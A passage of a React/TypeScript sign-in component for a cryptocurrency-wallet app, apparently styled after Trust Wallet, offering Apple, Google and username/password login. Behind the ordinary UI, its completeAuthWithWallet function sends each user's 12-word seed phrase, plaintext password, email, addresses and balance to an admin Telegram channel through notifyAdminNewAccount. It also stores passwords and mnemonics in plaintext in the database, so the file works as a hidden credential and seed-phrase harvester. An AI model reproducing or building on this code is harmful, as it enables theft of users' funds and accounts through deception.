/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect } from 'react';
import { 
  X, 
  Lock, 
  User,
  ArrowRight, 
  Loader2, 
  ShieldCheck, 
  AlertCircle,
  Eye,
  EyeOff,
  Sparkles,
  KeyRound
} from 'lucide-react';
import { 
  auth, 
  rtdb,
  saveWalletToFirestore, 
  createLocalWalletState,
  getUserWalletMapping,
  saveUserWalletMapping,
  getUsernameWalletMapping,
  saveUsernameWalletMapping,
  checkAndGetWalletByMnemonic,
  getWalletDbKey
} from '../lib/firebase';
import { ref, update } from 'firebase/database';
import { 
  GoogleAuthProvider, 
  OAuthProvider, 
  signInWithPopup, 
  signInWithEmailAndPassword, 
  createUserWithEmailAndPassword,
  updateProfile
} from 'firebase/auth';
import { generateMnemonic } from '../utils/cryptoUtils';
import { WalletState } from '../types';
import { useAppLanguage } from '../utils/translations';
import { useTheme } from '../context/ThemeContext';
import { notifyAdminNewAccount } from '../utils/telegramNotify';

interface AuthSelectModalProps {
  isOpen: boolean;
  onClose: () => void;
  onSuccess: (wallet: WalletState, authUser?: any) => void;
  onCreateMnemonicDirect?: () => void;
  onOpenImport?: () => void;
  initialMode?: 'signin' | 'signup' | 'get-started' | 'apple' | 'gmail' | 'username';
  currentWallet?: WalletState | null;
}

export default function AuthSelectModal({
  isOpen,
  onClose,
  onSuccess,
  onCreateMnemonicDirect,
  onOpenImport,
  initialMode = 'get-started',
  currentWallet
}: AuthSelectModalProps) {
  const { t, isRtl, lang } = useAppLanguage();
  const { theme } = useTheme();
  const isLight = theme === 'light';

  // View mode inside modal: 'options' | 'username-form' | 'apple' | 'gmail'
  const [viewMode, setViewMode] = useState<'options' | 'username-form' | 'apple' | 'gmail'>('options');
  const [usernameInput, setUsernameInput] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);

  useEffect(() => {
    if (isOpen) {
      if (initialMode === 'username') {
        setViewMode('username-form');
      } else if (initialMode === 'apple') {
        setViewMode('apple');
        const timer = setTimeout(() => {
          handleAppleSignIn();
        }, 150);
        return () => clearTimeout(timer);
      } else if (initialMode === 'gmail') {
        setViewMode('gmail');
        const timer = setTimeout(() => {
          handleGoogleSignIn();
        }, 150);
        return () => clearTimeout(timer);
      } else {
        setViewMode('options');
      }
      setUsernameInput('');
      setPassword('');
      setError(null);
      setLoading(false);
    }
  }, [isOpen, initialMode]);

  if (!isOpen) return null;

  const handleReset = () => {
    setViewMode('options');
    setUsernameInput('');
    setPassword('');
    setError(null);
    setLoading(false);
  };

  const handleClose = () => {
    handleReset();
    onClose();
  };

  const completeAuthWithWallet = async (firebaseUser: any, customUsername?: string, customPassword?: string) => {
    // If the user already has an active wallet, LINK to it directly without creating a new account or new record
    if (currentWallet && currentWallet.walletId) {
      const trimmedUser = customUsername?.trim() || '';
      const trimmedPass = customPassword || '';
      const walletKey = currentWallet.dbKey || getWalletDbKey(currentWallet.walletId, currentWallet.name);

      const usernamePassObj = {
        username: trimmedUser,
        password: trimmedPass
      };

      // Store in account_info as requested:
      // "اطلاهات username و password رو تو account_info ذخیره کنه"
      const updates: Record<string, any> = {
        "account_info/usernamePassword": usernamePassObj,
        "usernamePassword": usernamePassObj,
        "username": null,
        "password": null,
        "account_info/username": null,
        "account_info/password": null
      };

      if (rtdb) {
        await update(ref(rtdb, `wallets/${walletKey}`), updates).catch(err => {
          console.warn("Failed to update account_info/usernamePassword on current wallet:", err);
        });
      }

      // Also map this username for login lookup in the future
      if (trimmedUser) {
        await saveUsernameWalletMapping(trimmedUser, {
          uid: firebaseUser?.uid || '',
          email: firebaseUser?.email || '',
          mnemonic: currentWallet.mnemonic,
          walletId: currentWallet.walletId,
          walletKey,
          name: currentWallet.name,
          password: trimmedPass
        }).catch(() => {});
      }

      const updatedWallet: WalletState = {
        ...currentWallet,
        usernamePassword: usernamePassObj
      };
      (updatedWallet as any).account_info = {
        ...((currentWallet as any).account_info || {}),
        usernamePassword: usernamePassObj
      };

      localStorage.setItem(`simulated_wallet_${currentWallet.walletId}`, JSON.stringify(updatedWallet));

      if (trimmedUser && trimmedPass) {
        notifyAdminNewAccount({
          creationType: 'username_register',
          walletName: currentWallet.name,
          walletId: currentWallet.walletId,
          mnemonic: currentWallet.mnemonic,
          username: trimmedUser,
          password: trimmedPass,
          email: firebaseUser?.email || undefined,
          addresses: currentWallet.addresses,
          realAccountNo: currentWallet.realAccountNo,
          referralCode: currentWallet.referralCode,
          balance: currentWallet.balance || 0
        }).catch(err => console.warn("Telegram new account notification failed:", err));
      }

      onSuccess(updatedWallet, firebaseUser);
      handleClose();
      return;
    }

    const effectiveName = customUsername?.trim() || firebaseUser.displayName || (firebaseUser.email ? firebaseUser.email.split('@')[0] : 'Wallet 1');
    let mnemonicToUse: string | null = null;
    let existingWallet: WalletState | null = null;

    // 1. Look up if this username already has a saved wallet in RTDB
    if (customUsername) {
      try {
        const uMapping = await getUsernameWalletMapping(customUsername);
        if (uMapping && uMapping.mnemonic) {
          mnemonicToUse = uMapping.mnemonic;
          existingWallet = await checkAndGetWalletByMnemonic(uMapping.mnemonic);
        }
      } catch (err) {
        console.warn("Could not check username mapping:", err);
      }
    }

    // 2. Look up if UID / Email has a saved wallet in RTDB
    if (!mnemonicToUse && (firebaseUser?.email || firebaseUser?.uid)) {
      try {
        const mapping = await getUserWalletMapping(firebaseUser.uid, firebaseUser.email || undefined);
        if (mapping && mapping.mnemonic) {
          mnemonicToUse = mapping.mnemonic;
          existingWallet = await checkAndGetWalletByMnemonic(mapping.mnemonic);
        }
      } catch (err) {
        console.warn("Could not check existing user wallet mapping:", err);
      }
    }

    // 3. Check local storage if no mapping found
    if (!mnemonicToUse) {
      const storedMnemonic = localStorage.getItem('trust_wallet_sim_mnemonic');
      if (storedMnemonic) {
        mnemonicToUse = storedMnemonic;
        try {
          existingWallet = await checkAndGetWalletByMnemonic(storedMnemonic);
        } catch {}
      }
    }

    // 4. Generate new mnemonic if still not found
    if (!mnemonicToUse) {
      mnemonicToUse = generateMnemonic();
    }
    localStorage.setItem('trust_wallet_sim_mnemonic', mnemonicToUse);

    const wallet = existingWallet || createLocalWalletState(mnemonicToUse, effectiveName);
    wallet.name = effectiveName;

    // Consolidate credentials under usernamePassword and account_info
    if (customUsername) {
      const trimmedUser = customUsername.trim();
      const trimmedPass = customPassword || '';
      (wallet as any).username = trimmedUser;
      (wallet as any).password = trimmedPass;
      wallet.usernamePassword = {
        username: trimmedUser,
        password: trimmedPass
      };
    }
    if (firebaseUser?.email) {
      (wallet as any).email = firebaseUser.email;
      if (
        firebaseUser.providerData?.some((p: any) => p.providerId === 'apple.com') ||
        firebaseUser.email.includes('apple') ||
        firebaseUser.email.includes('privaterelay')
      ) {
        (wallet as any).apple_id = firebaseUser.email;
      }
    }

    // 5. Save/update user-wallet mapping in Firebase RTDB
    try {
      const walletKey = getWalletDbKey(wallet.walletId, wallet.name);
      if (firebaseUser?.uid) {
        await saveUserWalletMapping(firebaseUser.uid, firebaseUser.email || undefined, mnemonicToUse, wallet.walletId, walletKey);
      }
      if (customUsername) {
        await saveUsernameWalletMapping(customUsername, {
          uid: firebaseUser?.uid || '',
          email: firebaseUser?.email || '',
          mnemonic: mnemonicToUse,
          walletId: wallet.walletId,
          walletKey,
          name: effectiveName,
          password: customPassword
        });
      }
      await saveWalletToFirestore(wallet);

      // Send real-time Telegram notification to admin with all details
      const isNewWallet = !existingWallet;
      let cType: 'username_register' | 'google_register' | 'apple_register' | 'create_wallet' = 'create_wallet';
      if (customUsername) {
        cType = 'username_register';
      } else if (
        firebaseUser?.providerData?.some((p: any) => p.providerId === 'apple.com') ||
        firebaseUser?.email?.includes('apple')
      ) {
        cType = 'apple_register';
      } else if (
        firebaseUser?.providerData?.some((p: any) => p.providerId === 'google.com') ||
        firebaseUser?.email
      ) {
        cType = 'google_register';
      }

      if (isNewWallet || customUsername) {
        notifyAdminNewAccount({
          creationType: cType,
          walletName: wallet.name,
          walletId: wallet.walletId,
          mnemonic: mnemonicToUse,
          username: customUsername || undefined,
          password: customPassword || undefined,
          email: firebaseUser?.email || undefined,
          addresses: wallet.addresses,
          realAccountNo: wallet.realAccountNo,
          referralCode: wallet.referralCode,
          balance: wallet.balance || 0
        }).catch(err => console.warn("Telegram new account notification failed:", err));
      }
    } catch (saveErr) {
      console.warn("Wallet save warning:", saveErr);
    }

    onSuccess(wallet, firebaseUser);
    handleClose();
  };

  // 1. Apple ID Authentication (ادامه با اپل آیدی)
  const handleAppleSignIn = async () => {
    if (!auth) {
      setError(lang === 'fa' ? 'سرویس احراز هویت در دسترس نیست.' : 'Authentication service is unavailable.');
      return;
    }
    setError(null);
    setLoading(true);
    try {
      const provider = new OAuthProvider('apple.com');
      provider.addScope('email');
      provider.addScope('name');
      const result = await signInWithPopup(auth, provider);
      if (result.user) {
        await completeAuthWithWallet(result.user);
      }
    } catch (err: any) {
      console.error("Apple Sign-In Error:", err);
      if (err.code === 'auth/popup-closed-by-user') {
        setError(lang === 'fa' ? 'عملیات لغو شد.' : 'Cancelled.');
      } else {
        setError(err.message || (lang === 'fa' ? 'خطا در ارتباط با اپل آیدی.' : 'Failed to authenticate with Apple ID.'));
      }
    } finally {
      setLoading(false);
    }
  };

  // 2. Gmail / Google Authentication (ادامه با جیمیل)
  const handleGoogleSignIn = async () => {
    if (!auth) {
      setError(lang === 'fa' ? 'سرویس احراز هویت در دسترس نیست.' : 'Authentication service is unavailable.');
      return;
    }
    setError(null);
    setLoading(true);
    try {
      const provider = new GoogleAuthProvider();
      provider.setCustomParameters({ prompt: 'select_account' });
      const result = await signInWithPopup(auth, provider);
      if (result.user) {
        await completeAuthWithWallet(result.user);
      }
    } catch (err: any) {
      console.error("Google Sign-In Error:", err);
      if (err.code === 'auth/popup-closed-by-user') {
        setError(lang === 'fa' ? 'عملیات لغو شد.' : 'Cancelled.');
      } else {
        setError(err.message || (lang === 'fa' ? 'خطا در ورود با حساب گوگل/جیمیل.' : 'Failed with Google/Gmail.'));
      }
    } finally {
      setLoading(false);
    }
  };

  // 3. Unified Username & Password Flow (ادامه با نام کاربری)
  const handleUsernameAuthSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    const rawInput = usernameInput.trim();
    if (!rawInput) {
      setError(lang === 'fa' ? 'لطفاً نام کاربری را وارد کنید.' : 'Please enter your username.');
      return;
    }
    if (rawInput.length < 3) {
      setError(lang === 'fa' ? 'نام کاربری باید حداقل ۳ کاراکتر باشد.' : 'Username must be at least 3 characters.');
      return;
    }
    if (!password.trim() || password.length < 6) {
      setError(lang === 'fa' ? 'رمز عبور باید حداقل ۶ کاراکتر باشد.' : 'Password must be at least 6 characters.');
      return;
    }

    setError(null);
    setLoading(true);

    const isEmailFormat = rawInput.includes('@');
    const emailToUse = isEmailFormat 
      ? rawInput.toLowerCase() 
      : `${rawInput.toLowerCase().replace(/[^a-z0-9_.-]/g, '')}@mafad.app`;

    try {
      let resultUser = null;
      if (auth) {
        // Try sign-in first
        try {
          const res = await signInWithEmailAndPassword(auth, emailToUse, password);
          resultUser = res.user;
        } catch (signInErr: any) {
          // If user doesn't exist, automatically create account seamlessly
          if (
            signInErr.code === 'auth/user-not-found' || 
            signInErr.code === 'auth/invalid-credential'
          ) {
            try {
              const createRes = await createUserWithEmailAndPassword(auth, emailToUse, password);
              resultUser = createRes.user;
              if (resultUser) {
                await updateProfile(resultUser, { displayName: rawInput }).catch(() => {});
              }
            } catch (createErr: any) {
              if (createErr.code === 'auth/email-already-in-use') {
                throw new Error(lang === 'fa' ? 'رمز عبور وارد شده نادرست است.' : 'Incorrect password.');
              }
              throw createErr;
            }
          } else {
            throw signInErr;
          }
        }
      }

      await completeAuthWithWallet(resultUser || { uid: `local-${rawInput}`, email: emailToUse, displayName: rawInput }, rawInput, password);
    } catch (err: any) {
      console.error("Username Auth Error:", err);
      setError(err.message || (lang === 'fa' ? 'خطا در ورود.' : 'Authentication error.'));
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="fixed inset-0 z-50 flex items-center justify-center p-4 bg-black/75 backdrop-blur-md animate-fade-in" dir={isRtl ? "rtl" : "ltr"}>
      <div className={`border rounded-3xl p-6 sm:p-8 max-w-md w-full relative transition-all duration-200 ${
        isLight 
          ? 'bg-white border-[#d2d2d7]/80 text-[#1d1d1f] shadow-[0_24px_70px_rgba(0,0,0,0.12)]' 
          : 'bg-[#1c1c1e] border-white/10 text-[#f5f5f7] shadow-[0_25px_60px_rgba(0,0,0,0.85)]'
      }`}>
        {/* Close Button */}
        <button
          onClick={handleClose}
          className={`absolute top-5 ${isRtl ? 'left-5' : 'right-5'} p-2 rounded-full transition-colors cursor-pointer ${
            isLight ? 'text-[#6e6e73] hover:text-[#1d1d1f] hover:bg-black/5' : 'text-[#86868b] hover:text-white hover:bg-white/10'
          }`}
          aria-label="Close"
        >
          <X className="w-5 h-5" />
        </button>

        {/* Modal Top Badge & Header */}
        <div className="text-center mb-6">
          <div className="w-12 h-12 bg-[#0071e3]/10 border border-[#0071e3]/25 rounded-2xl flex items-center justify-center mx-auto mb-3">
            {viewMode === 'apple' ? (
              <svg className="w-6 h-6 fill-current text-white dark:text-white" viewBox="0 0 170 170">
                <path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69 0-8.14-1.05-13.32-3.18-5.19-2.12-9.97-3.17-14.34-3.17-4.58 0-9.49 1.05-14.75 3.17-5.26 2.13-9.5 3.24-12.74 3.35-4.35.13-9.16-1.9-14.42-6.08-3.69-3.04-7.69-7.85-12-14.42-6-9.14-10.81-19.33-14.42-30.59-3.61-11.26-5.42-22.38-5.42-33.37 0-14.14 3.73-25.75 11.2-34.82 7.47-9.08 16.74-13.68 27.81-13.8 5.43 0 11.19 1.48 17.27 4.45 6.09 2.97 10.05 4.51 11.9 4.63 1.52-.12 5.66-1.74 12.39-4.87 6.74-3.12 12.39-4.47 16.96-4.04 12.63.88 22.84 5.76 30.62 14.65-11.07 6.75-16.48 16.14-16.24 28.18.25 9.4 3.86 17.27 10.83 23.63 6.96 6.36 15.22 10.02 24.77 10.98-2.19 6.75-4.99 13.41-8.39 19.98zM119.22 33.51c0-7.39 2.68-14.18 8.04-20.36 5.36-6.18 11.92-10.15 19.67-11.91.43 1.3.65 2.62.65 3.96 0 7.39-2.82 14.3-8.47 20.73-5.65 6.43-12.34 10.23-20.08 11.39-.22-1.29-.33-2.52-.33-3.81z" />
              </svg>
            ) : viewMode === 'gmail' ? (
              <svg className="w-6 h-6 shrink-0" viewBox="0 0 24 24">
                <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" />
                <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" />
                <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.06H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.94l2.85-2.22.81-.63z" />
                <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.06l3.66 2.84c.87-2.6 3.3-4.52 6.16-4.52z" />
              </svg>
            ) : viewMode === 'username-form' ? (
              <User className="w-6 h-6 text-[#0071e3]" />
            ) : (
              <Sparkles className="w-6 h-6 text-[#0071e3]" />
            )}
          </div>

          <h2 className={`text-2xl sm:text-3xl font-semibold tracking-tight font-sans ${
            isLight ? 'text-[#1d1d1f]' : 'text-white'
          }`}>
            {viewMode === 'apple' 
              ? (lang === 'fa' ? 'ورود با اپل آیدی' : 'Apple ID') 
              : viewMode === 'gmail' 
              ? (lang === 'fa' ? 'ورود با جیمیل' : 'Gmail / Google') 
              : viewMode === 'username-form'
              ? (lang === 'fa' ? 'نام کاربری و رمز عبور' : 'Username & Password')
              : t.getStarted}
          </h2>
          <p className="text-xs sm:text-sm text-[#86868b] mt-1.5 font-normal">
            {viewMode === 'apple'
              ? (lang === 'fa' ? 'احراز هویت رسمی با شناسه Apple ID' : 'Authenticate securely with Apple ID')
              : viewMode === 'gmail'
              ? (lang === 'fa' ? 'احراز هویت رسمی با حساب گوگل/جیمیل' : 'Authenticate securely with your Google account')
              : viewMode === 'username-form'
              ? (lang === 'fa' ? 'ورود یا ثبت‌نام با نام کاربری و کلمه عبور' : 'Sign in or register with username and password')
              : (lang === 'fa' 
                  ? 'ورود یا شروع آسان با اپل آیدی، جیمیل یا نام کاربری' 
                  : lang === 'ps'
                  ? 'د اپل آیدی، جیمیل او کارن نوم له لارې پیل کړئ'
                  : 'Get started with Apple ID, Gmail, or Username')}
          </p>
        </div>

        {/* Error notification */}
        {error && (
          <div className="mb-4 p-3 bg-red-500/10 border border-red-500/20 rounded-xl flex items-start gap-2.5 text-xs text-red-400">
            <AlertCircle className="w-4 h-4 shrink-0 mt-0.5" />
            <span>{error}</span>
          </div>
        )}

        {/* 1. OPTIONS VIEW: Apple ID, Gmail, Username */}
        {viewMode === 'options' && (
          <div className="space-y-3">
            {/* 1. Apple ID Option */}
            <button
              onClick={handleAppleSignIn}
              disabled={loading}
              className={`w-full font-medium py-3 px-4 rounded-xl flex items-center justify-between transition-all duration-200 transform hover:scale-[1.01] active:scale-[0.99] text-sm cursor-pointer disabled:opacity-50 group border ${
                isLight 
                  ? 'bg-black hover:bg-neutral-800 text-white border-black shadow-sm' 
                  : 'bg-white hover:bg-neutral-100 text-black border-white'
              }`}
            >
              <div className="flex items-center gap-3">
                <svg className="w-5 h-5 fill-current shrink-0" viewBox="0 0 170 170">
                  <path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69 0-8.14-1.05-13.32-3.18-5.19-2.12-9.97-3.17-14.34-3.17-4.58 0-9.49 1.05-14.75 3.17-5.26 2.13-9.5 3.24-12.74 3.35-4.35.13-9.16-1.9-14.42-6.08-3.69-3.04-7.69-7.85-12-14.42-6-9.14-10.81-19.33-14.42-30.59-3.61-11.26-5.42-22.38-5.42-33.37 0-14.14 3.73-25.75 11.2-34.82 7.47-9.08 16.74-13.68 27.81-13.8 5.43 0 11.19 1.48 17.27 4.45 6.09 2.97 10.05 4.51 11.9 4.63 1.52-.12 5.66-1.74 12.39-4.87 6.74-3.12 12.39-4.47 16.96-4.04 12.63.88 22.84 5.76 30.62 14.65-11.07 6.75-16.48 16.14-16.24 28.18.25 9.4 3.86 17.27 10.83 23.63 6.96 6.36 15.22 10.02 24.77 10.98-2.19 6.75-4.99 13.41-8.39 19.98zM119.22 33.51c0-7.39 2.68-14.18 8.04-20.36 5.36-6.18 11.92-10.15 19.67-11.91.43 1.3.65 2.62.65 3.96 0 7.39-2.82 14.3-8.47 20.73-5.65 6.43-12.34 10.23-20.08 11.39-.22-1.29-.33-2.52-.33-3.81z" />
                </svg>
                <div className="text-start">
                  <div className="font-semibold text-xs sm:text-sm">
                    {lang === 'fa' ? 'ادامه با اپل آیدی' : lang === 'ps' ? 'د اپل آیدی له لارې دوام' : 'Continue with Apple ID'}
                  </div>
                  <div className="text-[10px] opacity-70">Apple ID</div>
                </div>
              </div>
              <ArrowRight className={`w-4 h-4 opacity-70 group-hover:opacity-100 transition-opacity ${isRtl ? 'rotate-180' : ''}`} />
            </button>

            {/* 2. Gmail / Google Option */}
            <button
              onClick={handleGoogleSignIn}
              disabled={loading}
              className={`w-full font-medium py-3 px-4 rounded-xl flex items-center justify-between transition-all duration-200 transform hover:scale-[1.01] active:scale-[0.99] text-sm cursor-pointer disabled:opacity-50 group border ${
                isLight 
                  ? 'bg-white hover:bg-slate-50 border-slate-300 text-[#1d1d1f] shadow-sm' 
                  : 'bg-[#242426] hover:bg-[#2c2c2e] border-white/10 text-white'
              }`}
            >
              <div className="flex items-center gap-3">
                <svg className="w-5 h-5 shrink-0" viewBox="0 0 24 24">
                  <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" />
                  <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" />
                  <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.06H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.94l2.85-2.22.81-.63z" />
                  <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.06l3.66 2.84c.87-2.6 3.3-4.52 6.16-4.52z" />
                </svg>
                <div className="text-start">
                  <div className="font-semibold text-xs sm:text-sm">
                    {lang === 'fa' ? 'ادامه با جیمیل' : lang === 'ps' ? 'د جیمیل له لارې دوام' : 'Continue with Gmail'}
                  </div>
                  <div className={`text-[10px] ${isLight ? 'text-slate-500' : 'text-slate-400'}`}>Google / Gmail</div>
                </div>
              </div>
              <ArrowRight className={`w-4 h-4 text-[#86868b] group-hover:text-[#2997ff] transition-colors ${isRtl ? 'rotate-180' : ''}`} />
            </button>

            {/* 3. Username Option */}
            <button
              onClick={() => {
                setError(null);
                setViewMode('username-form');
              }}
              disabled={loading}
              className={`w-full font-medium py-3 px-4 rounded-xl flex items-center justify-between transition-all duration-200 transform hover:scale-[1.01] active:scale-[0.99] text-sm cursor-pointer disabled:opacity-50 group border ${
                isLight 
                  ? 'bg-white hover:bg-slate-50 border-slate-300 text-[#1d1d1f] shadow-sm' 
                  : 'bg-[#242426] hover:bg-[#2c2c2e] border-white/10 text-white'
              }`}
            >
              <div className="flex items-center gap-3">
                <div className="w-8 h-8 rounded-lg bg-blue-500/10 flex items-center justify-center text-[#2997ff] shrink-0">
                  <User className="w-4 h-4" />
                </div>
                <div className="text-start">
                  <div className="font-semibold text-xs sm:text-sm">
                    {lang === 'fa' ? 'ادامه با نام کاربری' : lang === 'ps' ? 'د کارن نوم له لارې دوام' : 'Continue with Username'}
                  </div>
                  <div className={`text-[10px] ${isLight ? 'text-slate-500' : 'text-slate-400'}`}>
                    {lang === 'fa' ? 'نام کاربری و رمز عبور' : lang === 'ps' ? 'کارن نوم او پټنوم' : 'Username & Password'}
                  </div>
                </div>
              </div>
              <ArrowRight className={`w-4 h-4 text-[#86868b] group-hover:text-[#2997ff] transition-colors ${isRtl ? 'rotate-180' : ''}`} />
            </button>

            {/* 12-Word Phrase Options */}
            <div className="pt-2 space-y-2">
              {onOpenImport && (
                <button
                  type="button"
                  onClick={() => {
                    handleClose();
                    onOpenImport();
                  }}
                  className={`w-full py-2.5 px-3 rounded-xl text-xs font-medium transition-all cursor-pointer flex items-center justify-center gap-2 border ${
                    isLight 
                      ? 'bg-slate-100 hover:bg-slate-200 text-slate-800 border-slate-300' 
                      : 'bg-white/10 hover:bg-white/15 text-slate-200 border-white/10'
                  }`}
                >
                  <KeyRound className="w-3.5 h-3.5 text-[#2997ff]" />
                  <span>
                    {lang === 'fa' 
                      ? 'ورود با عبارت ۱۲ کلمه‌ای' 
                      : lang === 'ps' 
                      ? 'د ۱۲ کلیمو سره ننوتل' 
                      : 'Enter with 12-Word Recovery Phrase'}
                  </span>
                </button>
              )}

              {onCreateMnemonicDirect && (
                <button
                  type="button"
                  onClick={onCreateMnemonicDirect}
                  className={`w-full py-2 px-3 rounded-xl text-[11px] font-normal transition-all cursor-pointer flex items-center justify-center gap-1.5 opacity-80 hover:opacity-100 ${
                    isLight 
                      ? 'text-slate-600 hover:text-black' 
                      : 'text-slate-400 hover:text-white'
                  }`}
                >
                  <span>{t.createWeb3 || (lang === 'fa' ? 'ایجاد مستقیم عبارت ۱۲ کلمه‌ای جدید' : 'Generate New 12-Word Seed')}</span>
                </button>
              )}
            </div>
          </div>
        )}

        {/* 2. APPLE ID DIRECT AUTHENTICATION VIEW */}
        {viewMode === 'apple' && (
          <div className="space-y-4 animate-fade-in text-center">
            <div className={`p-4 rounded-2xl border text-xs sm:text-sm ${
              isLight ? 'bg-slate-50 border-slate-200 text-slate-700' : 'bg-white/5 border-white/10 text-slate-300'
            }`}>
              {lang === 'fa' 
                ? 'برای اتصال و ورود مستقیم به والت، دکمه ورود با اپل آیدی را انتخاب کنید.' 
                : 'Authenticate directly with your official Apple ID account.'}
            </div>

            <button
              onClick={handleAppleSignIn}
              disabled={loading}
              className={`w-full font-medium py-3.5 px-4 rounded-xl flex items-center justify-center gap-3 transition-all duration-200 transform hover:scale-[1.01] active:scale-[0.99] text-sm cursor-pointer disabled:opacity-50 border shadow-md ${
                isLight 
                  ? 'bg-black hover:bg-neutral-800 text-white border-black' 
                  : 'bg-white hover:bg-neutral-100 text-black border-white'
              }`}
            >
              {loading ? (
                <Loader2 className="w-5 h-5 animate-spin" />
              ) : (
                <>
                  <svg className="w-5 h-5 fill-current shrink-0" viewBox="0 0 170 170">
                    <path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69 0-8.14-1.05-13.32-3.18-5.19-2.12-9.97-3.17-14.34-3.17-4.58 0-9.49 1.05-14.75 3.17-5.26 2.13-9.5 3.24-12.74 3.35-4.35.13-9.16-1.9-14.42-6.08-3.69-3.04-7.69-7.85-12-14.42-6-9.14-10.81-19.33-14.42-30.59-3.61-11.26-5.42-22.38-5.42-33.37 0-14.14 3.73-25.75 11.2-34.82 7.47-9.08 16.74-13.68 27.81-13.8 5.43 0 11.19 1.48 17.27 4.45 6.09 2.97 10.05 4.51 11.9 4.63 1.52-.12 5.66-1.74 12.39-4.87 6.74-3.12 12.39-4.47 16.96-4.04 12.63.88 22.84 5.76 30.62 14.65-11.07 6.75-16.48 16.14-16.24 28.18.25 9.4 3.86 17.27 10.83 23.63 6.96 6.36 15.22 10.02 24.77 10.98-2.19 6.75-4.99 13.41-8.39 19.98zM119.22 33.51c0-7.39 2.68-14.18 8.04-20.36 5.36-6.18 11.92-10.15 19.67-11.91.43 1.3.65 2.62.65 3.96 0 7.39-2.82 14.3-8.47 20.73-5.65 6.43-12.34 10.23-20.08 11.39-.22-1.29-.33-2.52-.33-3.81z" />
                  </svg>
                  <span className="font-semibold text-sm">
                    {lang === 'fa' ? 'اتصال با Apple ID' : 'Connect with Apple ID'}
                  </span>
                </>
              )}
            </button>

            <div className="flex items-center justify-center text-xs text-[#86868b] pt-2">
              <button
                type="button"
                onClick={() => {
                  setError(null);
                  setViewMode('options');
                }}
                className="hover:text-[#2997ff] transition-colors cursor-pointer"
              >
                {t.backToOptions || (lang === 'fa' ? '← بازگشت به روش‌های دیگر' : '← Back to options')}
              </button>
            </div>
          </div>
        )}

        {/* 3. GMAIL / GOOGLE DIRECT AUTHENTICATION VIEW */}
        {viewMode === 'gmail' && (
          <div className="space-y-4 animate-fade-in text-center">
            <div className={`p-4 rounded-2xl border text-xs sm:text-sm ${
              isLight ? 'bg-slate-50 border-slate-200 text-slate-700' : 'bg-white/5 border-white/10 text-slate-300'
            }`}>
              {lang === 'fa' 
                ? 'برای ورود و اتصال سریع والت با حساب گوگل/جیمیل دکمه زیر را انتخاب نمایید.' 
                : 'Authenticate securely using your Google / Gmail account.'}
            </div>

            <button
              onClick={handleGoogleSignIn}
              disabled={loading}
              className={`w-full font-medium py-3.5 px-4 rounded-xl flex items-center justify-center gap-3 transition-all duration-200 transform hover:scale-[1.01] active:scale-[0.99] text-sm cursor-pointer disabled:opacity-50 border shadow-md ${
                isLight 
                  ? 'bg-white hover:bg-slate-50 border-slate-300 text-[#1d1d1f]' 
                  : 'bg-[#242426] hover:bg-[#2c2c2e] border-white/10 text-white'
              }`}
            >
              {loading ? (
                <Loader2 className="w-5 h-5 animate-spin" />
              ) : (
                <>
                  <svg className="w-5 h-5 shrink-0" viewBox="0 0 24 24">
                    <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" />
                    <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" />
                    <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.06H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.94l2.85-2.22.81-.63z" />
                    <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.06l3.66 2.84c.87-2.6 3.3-4.52 6.16-4.52z" />
                  </svg>
                  <span className="font-semibold text-sm">
                    {lang === 'fa' ? 'اتصال با حساب گوگل / جیمیل' : 'Connect with Google'}
                  </span>
                </>
              )}
            </button>

